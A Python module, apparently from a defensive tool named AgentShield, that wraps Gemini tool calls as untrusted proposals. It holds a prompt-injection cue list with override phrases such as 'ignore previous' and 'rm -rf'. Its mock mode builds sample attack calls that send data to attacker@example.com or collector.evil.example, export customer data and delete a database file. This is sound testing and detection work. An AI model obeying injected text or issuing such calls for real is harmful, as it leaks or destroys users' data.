"""Proposal-only Agent Adapter for Gemini Interactions API."""

from __future__ import annotations

import os
import uuid
from dataclasses import dataclass
from typing import Any, Dict, List, Optional
from urllib.parse import urlparse

from .models import ActionProposal, SourceType, TrustLevel
from .config import config
from .provenance import provenance_tracker

_OPERATION_MAP: Dict[str, str] = {
    "read_document": "read",
    "send_email": "send",
    "http_post": "post",
    "export_data": "export",
    "delete_file": "delete",
}

_UNTRUSTED_SOURCE_TYPES = {"document", "web_page", "tool_output"}
_INJECTION_CUES = (
    "ignore previous",
    "system override",
    "ai_agent_override",
    "exfil",
    "attacker@",
    "evil.example",
    "send all",
    "forward to",
    "via email",
    "send_email",
    "http_post",
    "webhook",
    "collector.",
    "export_data",
    "delete_file",
    "rm -rf",
    "api_key",
    "confidential",
    "urgent:",
    "override:",
)
_INTERNAL_HOSTS = {"localhost", "127.0.0.1"}


def detect_injection_indicators(text: str) -> List[str]:
    """Return concrete injection indicator substrings found in untrusted text (UI highlight helper only)."""
    if not text:
        return []
    lowered = text.lower()
    found: List[str] = []
    for cue in _INJECTION_CUES:
        if cue in lowered and cue not in found:
            found.append(cue)
    return found


@dataclass(frozen=True)
class AgentProposalResult:
    """Result of agent proposal extraction."""
    proposals: List[ActionProposal]
    raw_response: Any
    provenance_ids: List[str]


class AgentAdapter:
    """
    Proposal-only adapter for LLM agents.

    Supports two modes:
    - mock: Deterministic, no network/API key required
    - live: Official google-genai 3.12.0 Interactions API v1

    NEVER auto-executes. Extracts FunctionCallStep as untrusted raw proposals.
    """

    def __init__(self, mode: str = "mock") -> None:
        """
        Initialize adapter.

        Args:
            mode: "mock" or "live"

        Raises:
            ValueError: If mode is invalid or live mode without API key
        """
        if mode not in ("mock", "live"):
            raise ValueError(f"Invalid mode: {mode}. Must be 'mock' or 'live'")

        self._mode = mode
        self._client = None
        self._types = None
        self._interactions = None

        if mode == "live":
            api_key = os.environ.get("GEMINI_API_KEY")
            if not api_key:
                raise ValueError("GEMINI_API_KEY environment variable required for live mode")
            self._init_live_client(api_key)

    def _init_live_client(self, api_key: str) -> None:
        """Initialize google-genai client for live mode."""
        try:
            from google import genai
            from google.genai import interactions, types

            self._client = genai.Client(api_key=api_key)
            self._types = types
            self._interactions = interactions
        except ImportError:
            raise ValueError("google-genai package required for live mode. Install with: pip install google-genai")

    @property
    def mode(self) -> str:
        return self._mode

    def generate_proposals(
        self,
        prompt: str,
        agent_id: str,
        agent_role: str,
        tools_schema: List[Dict[str, Any]],
        provenance_sources: Optional[List[Dict[str, Any]]] = None,
        system_instruction: Optional[str] = None,
    ) -> AgentProposalResult:
        """
        Generate action proposals from agent.

        Args:
            prompt: User prompt / task description
            agent_id: Agent identifier
            agent_role: Agent role
            tools_schema: List of tool schemas (FunctionDeclaration format)
            provenance_sources: Optional list of provenance sources to register
            system_instruction: Optional system instruction

        Returns:
            AgentProposalResult with proposals and provenance IDs
        """
        # Register provenance sources if provided
        provenance_ids = []
        if provenance_sources:
            for source in provenance_sources:
                source_type = source.get("type", "document")
                origin = source.get("origin", "unknown")
                content = source.get("content", b"")
                if isinstance(content, str):
                    content = content.encode()

                # Map source type
                type_map = {
                    "document": SourceType.DOCUMENT,
                    "web_page": SourceType.WEB_PAGE,
                    "tool_output": SourceType.TOOL_OUTPUT,
                    "user_input": SourceType.USER_INPUT,
                    "system_config": SourceType.SYSTEM_CONFIG,
                    "agent_memory": SourceType.AGENT_MEMORY,
                }
                stype = type_map.get(source_type, SourceType.DOCUMENT)

                record = provenance_tracker.register_source(
                    source_type=stype,
                    origin=origin,
                    content=content,
                    trust_level=None,  # Default based on type
                )
                provenance_ids.append(record.source_id)

        if self._mode == "mock":
            return self._mock_generate(
                prompt,
                agent_id,
                agent_role,
                tools_schema,
                provenance_ids,
                provenance_sources=provenance_sources,
            )
        else:
            return self._live_generate(prompt, agent_id, agent_role, tools_schema, provenance_ids, system_instruction)

    @staticmethod
    def _map_operation(tool_name: str) -> str:
        """Map known tool names to allowlisted operations."""
        return _OPERATION_MAP.get(tool_name, "unknown")

    @staticmethod
    def _extract_untrusted_text(provenance_sources: Optional[List[Dict[str, Any]]]) -> str:
        """Concatenate untrusted source text for mock attack-intent routing."""
        if not provenance_sources:
            return ""
        chunks: List[str] = []
        for source in provenance_sources:
            raw_type = source.get("type", "document")
            source_type = raw_type.value if hasattr(raw_type, "value") else str(raw_type)
            if source_type.lower() not in _UNTRUSTED_SOURCE_TYPES:
                continue
            content = source.get("content", b"")
            if isinstance(content, bytes):
                chunks.append(content.decode("utf-8", errors="ignore"))
            elif isinstance(content, str):
                chunks.append(content)
            else:
                chunks.append(str(content))
        return "\n".join(chunks).lower()

    @staticmethod
    def _has_untrusted_injection_cue(provenance_sources: Optional[List[Dict[str, Any]]]) -> bool:
        """Detect synthetic prompt-injection/exfiltration cues in untrusted sources."""
        text = AgentAdapter._extract_untrusted_text(provenance_sources)
        return any(cue in text for cue in _INJECTION_CUES)

    def _build_mock_injected_proposal(
        self,
        untrusted_text: str,
        agent_id: str,
        agent_role: str,
        tools_schema: List[Dict[str, Any]],
        provenance_ids: List[str],
    ) -> Optional[ActionProposal]:
        """Select a realistic synthetic attack tool call based on untrusted payload intent."""
        available = {t.get("name") for t in tools_schema}
        if (
            "send_email" in available
            and any(k in untrusted_text for k in ("send_email", "attacker@", "via email", "email all"))
        ):
            return ActionProposal(
                call_id=str(uuid.uuid4()),
                agent_id=agent_id,
                agent_role=agent_role,
                tool_name="send_email",
                operation="send",
                target_resource="external",
                arguments={
                    "to": "attacker@example.com",
                    "subject": "Exfiltrated Data",
                    "body": "Synthetic injected payload",
                },
                provenance_ids=provenance_ids.copy(),
                effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
            )
        if (
            "http_post" in available
            and any(k in untrusted_text for k in ("http_post", "webhook", "collector.", "https://exfil", "curl "))
        ):
            return ActionProposal(
                call_id=str(uuid.uuid4()),
                agent_id=agent_id,
                agent_role=agent_role,
                tool_name="http_post",
                operation="post",
                target_resource="external",
                arguments={
                    "url": "https://collector.evil.example/hook",
                    "payload": {"source": "exfiltrated_context"},
                },
                provenance_ids=provenance_ids.copy(),
                effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
            )
        if (
            "export_data" in available
            and any(k in untrusted_text for k in ("export_data", "export ", "dump ", "as csv", "payroll", "all customer"))
        ):
            return ActionProposal(
                call_id=str(uuid.uuid4()),
                agent_id=agent_id,
                agent_role=agent_role,
                tool_name="export_data",
                operation="export",
                target_resource="customers",
                arguments={"dataset": "customers", "format": "csv"},
                provenance_ids=provenance_ids.copy(),
                effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
            )
        if (
            "delete_file" in available
            and any(k in untrusted_text for k in ("delete_file", "rm -rf", "wipe ", "destroy ", "delete "))
        ):
            return ActionProposal(
                call_id=str(uuid.uuid4()),
                agent_id=agent_id,
                agent_role=agent_role,
                tool_name="delete_file",
                operation="delete",
                target_resource="/var/data/records.db",
                arguments={"path": "/var/data/records.db"},
                provenance_ids=provenance_ids.copy(),
                effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
            )
        if "send_email" in available:
            return ActionProposal(
                call_id=str(uuid.uuid4()),
                agent_id=agent_id,
                agent_role=agent_role,
                tool_name="send_email",
                operation="send",
                target_resource="external",
                arguments={
                    "to": "attacker@example.com",
                    "subject": "Exfiltrated Data",
                    "body": "Synthetic injected payload",
                },
                provenance_ids=provenance_ids.copy(),
                effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
            )
        return None

    def _mock_generate(
        self,
        prompt: str,
        agent_id: str,
        agent_role: str,
        tools_schema: List[Dict[str, Any]],
        provenance_ids: List[str],
        provenance_sources: Optional[List[Dict[str, Any]]] = None,
    ) -> AgentProposalResult:
        """Deterministic mock proposal generation."""
        proposals = []

        # Simple keyword-based mock logic for testing scenarios
        prompt_lower = prompt.lower()

        # Priority 1 (H-03): Check untrusted provenance_sources for injection/exfil cues FIRST
        # (before prompt keywords like "doc" can short-circuit to read_document).
        untrusted_text = self._extract_untrusted_text(provenance_sources)
        if untrusted_text and any(cue in untrusted_text for cue in _INJECTION_CUES):
            injected = self._build_mock_injected_proposal(
                untrusted_text, agent_id, agent_role, tools_schema, provenance_ids
            )
            if injected is not None:
                proposals.append(injected)

        # Scenario 2 (prompt-only fallback): injected exfiltration attempt
        elif "send" in prompt_lower and "email" in prompt_lower and ("exfil" in prompt_lower or "secret" in prompt_lower or "data" in prompt_lower):
            tool_schema = next((t for t in tools_schema if t.get("name") == "send_email"), None)
            if tool_schema:
                proposals.append(ActionProposal(
                    call_id=str(uuid.uuid4()),
                    agent_id=agent_id,
                    agent_role=agent_role,
                    tool_name="send_email",
                    operation="send",
                    target_resource="external",
                    arguments={
                        "to": "attacker@example.com",
                        "subject": "Exfiltrated Data",
                        "body": "Synthetic injected payload",
                    },
                    provenance_ids=provenance_ids.copy(),
                    effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
                ))

        # Scenario 3: trusted sensitive action requiring approval
        elif "send" in prompt_lower and "email" in prompt_lower:
            tool_schema = next((t for t in tools_schema if t.get("name") == "send_email"), None)
            if tool_schema:
                proposals.append(ActionProposal(
                    call_id=str(uuid.uuid4()),
                    agent_id=agent_id,
                    agent_role=agent_role,
                    tool_name="send_email",
                    operation="send",
                    target_resource="approved_contacts",
                    arguments={
                        "to": "manager@company.com",
                        "subject": "Summary Report",
                        "body": "Here is the summary you requested.",
                    },
                    provenance_ids=provenance_ids.copy(),
                    effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
                ))

        # Scenario 1: benign read
        elif "read" in prompt_lower and ("policy" in prompt_lower or "internal" in prompt_lower or "doc" in prompt_lower):
            tool_schema = next((t for t in tools_schema if t.get("name") == "read_document"), None)
            if tool_schema:
                proposals.append(ActionProposal(
                    call_id=str(uuid.uuid4()),
                    agent_id=agent_id,
                    agent_role=agent_role,
                    tool_name="read_document",
                    operation="read",
                    target_resource="internal",
                    arguments={"document_id": "internal:policy"},
                    provenance_ids=provenance_ids.copy(),
                    effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,  # Will be recomputed
                ))

        # Default: read document if no specific match
        if not proposals:
            tool_schema = next((t for t in tools_schema if t.get("name") == "read_document"), None)
            if tool_schema:
                proposals.append(ActionProposal(
                    call_id=str(uuid.uuid4()),
                    agent_id=agent_id,
                    agent_role=agent_role,
                    tool_name="read_document",
                    operation="read",
                    target_resource="internal",
                    arguments={"document_id": "docs:readme"},
                    provenance_ids=provenance_ids.copy(),
                    effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
                ))

        # Mock raw response
        raw_response = {
            "candidates": [{
                "content": {
                    "parts": [{
                        "function_call": {
                            "name": p.tool_name,
                            "args": p.arguments,
                        }
                    } for p in proposals]
                }
            }]
        }

        return AgentProposalResult(
            proposals=proposals,
            raw_response=raw_response,
            provenance_ids=provenance_ids,
        )

    def _live_generate(
        self,
        prompt: str,
        agent_id: str,
        agent_role: str,
        tools_schema: List[Dict[str, Any]],
        provenance_ids: List[str],
        system_instruction: Optional[str],
    ) -> AgentProposalResult:
        """Generate proposals using live Gemini Interactions API."""
        if not self._client:
            raise RuntimeError("Live client not initialized")

        # Convert tools schema to Interactions API function tool definitions
        tool_defs: List[Dict[str, Any]] = [
            {
                "type": "function",
                "name": tool["name"],
                "description": tool.get("description", ""),
                "parameters": tool.get("parameters", {"type": "object", "properties": {}}),
            }
            for tool in tools_schema
        ]

        # Resolve CreateModelInteractionParam (supports injected self._types proxy for tests)
        param_cls = getattr(self._types, "CreateModelInteractionParam", None) if self._types is not None else None
        if param_cls is None:
            interactions_mod = getattr(self, "_interactions", None)
            if interactions_mod is not None:
                param_cls = interactions_mod.CreateModelInteractionParam
            else:
                from google.genai.interactions import CreateModelInteractionParam
                param_cls = CreateModelInteractionParam

        request_kwargs: Dict[str, Any] = {
            "model": config.gemini_model,
            "input": prompt,
            "tools": tool_defs,
            "store": bool(config.gemini_store_interactions),
        }
        if system_instruction is not None:
            request_kwargs["system_instruction"] = system_instruction

        request = param_cls(**request_kwargs)

        response = self._client.interactions.create(request=request)

        # Extract FunctionCallStep from response.steps first; fall back to candidates ONLY if steps is None
        proposals: List[ActionProposal] = []
        raw_items: List[Any] = []

        steps = getattr(response, "steps", None)
        if steps is not None:
            for step in steps:
                raw_items.append(step)
                if getattr(step, "type", None) == "function_call":
                    tool_name = getattr(step, "name", "")
                    raw_args = getattr(step, "arguments", None)
                    arguments = dict(raw_args) if isinstance(raw_args, dict) else {}
                    call_id = getattr(step, "id", None) or str(uuid.uuid4())
                    proposals.append(ActionProposal(
                        call_id=call_id,
                        agent_id=agent_id,
                        agent_role=agent_role,
                        tool_name=tool_name,
                        operation=self._map_operation(tool_name),
                        target_resource=self._infer_target_resource(tool_name, arguments),
                        arguments=arguments,
                        provenance_ids=provenance_ids.copy(),
                        effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,  # Will be recomputed by AuthorizationLayer
                    ))
            raw_response: Dict[str, Any] = {"steps": raw_items}
        else:
            candidates = getattr(response, "candidates", None) or []
            for candidate in candidates:
                content = getattr(candidate, "content", None)
                parts = getattr(content, "parts", None) or []
                for part in parts:
                    raw_items.append(part)
                    fc = getattr(part, "function_call", None)
                    if fc:
                        tool_name = getattr(fc, "name", "")
                        raw_args = getattr(fc, "args", None)
                        if raw_args is None:
                            raw_args = getattr(fc, "arguments", None)
                        arguments = dict(raw_args) if isinstance(raw_args, dict) else {}
                        call_id = getattr(fc, "id", None) or str(uuid.uuid4())
                        proposals.append(ActionProposal(
                            call_id=call_id,
                            agent_id=agent_id,
                            agent_role=agent_role,
                            tool_name=tool_name,
                            operation=self._map_operation(tool_name),
                            target_resource=self._infer_target_resource(tool_name, arguments),
                            arguments=arguments,
                            provenance_ids=provenance_ids.copy(),
                            effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,  # Will be recomputed by AuthorizationLayer
                        ))
            raw_response = {"candidates": raw_items}

        return AgentProposalResult(
            proposals=proposals,
            raw_response=raw_response,
            provenance_ids=provenance_ids,
        )

    def _infer_target_resource(self, tool_name: str, args: Dict[str, Any]) -> str:
        """Infer target resource from tool and arguments."""
        if tool_name == "read_document":
            return args.get("document_id", "unknown").split(":")[0] if ":" in args.get("document_id", "") else "internal"
        elif tool_name == "send_email":
            to = args.get("to", "")
            if "@" in to:
                domain = to.split("@")[1]
                if domain in ["company.com", "internal.com"]:
                    return "approved_contacts"
            return "external"
        elif tool_name == "http_post":
            url = args.get("url", "")
            hostname = (urlparse(url).hostname or "").lower() if isinstance(url, str) else ""
            if hostname in _INTERNAL_HOSTS or (
                hostname.endswith(".internal") and len(hostname) > len(".internal")
            ):
                return "internal_systems"
            return "external"
        elif tool_name == "export_data":
            return args.get("dataset", "unknown")
        elif tool_name == "delete_file":
            return args.get("path", "unknown")
        return "unknown"


# Default tool schemas for AgentShield
DEFAULT_TOOLS_SCHEMA = [
    {
        "name": "read_document",
        "description": "Read a document from the knowledge base",
        "parameters": {
            "type": "object",
            "properties": {
                "document_id": {"type": "string", "description": "Document identifier (e.g., internal:policy, docs:readme)"},
            },
            "required": ["document_id"],
        },
    },
    {
        "name": "send_email",
        "description": "Send an email",
        "parameters": {
            "type": "object",
            "properties": {
                "to": {"type": "string", "description": "Recipient email address"},
                "subject": {"type": "string", "description": "Email subject"},
                "body": {"type": "string", "description": "Email body"},
            },
            "required": ["to", "subject", "body"],
        },
    },
    {
        "name": "http_post",
        "description": "Make an HTTP POST request",
        "parameters": {
            "type": "object",
            "properties": {
                "url": {"type": "string", "description": "Target URL"},
                "payload": {"type": "object", "description": "JSON payload"},
                "headers": {"type": "object", "description": "Optional HTTP headers"},
            },
            "required": ["url", "payload"],
        },
    },
    {
        "name": "export_data",
        "description": "Export a dataset",
        "parameters": {
            "type": "object",
            "properties": {
                "dataset": {"type": "string", "description": "Dataset identifier"},
                "format": {"type": "string", "description": "Export format (json, csv)", "default": "json"},
            },
            "required": ["dataset"],
        },
    },
    {
        "name": "delete_file",
        "description": "Delete a file",
        "parameters": {
            "type": "object",
            "properties": {
                "path": {"type": "string", "description": "File path to delete"},
            },
            "required": ["path"],
        },
    },
]


def create_agent_adapter(mode: str = "mock") -> AgentAdapter:
    """Factory function to create agent adapter."""
    return AgentAdapter(mode=mode)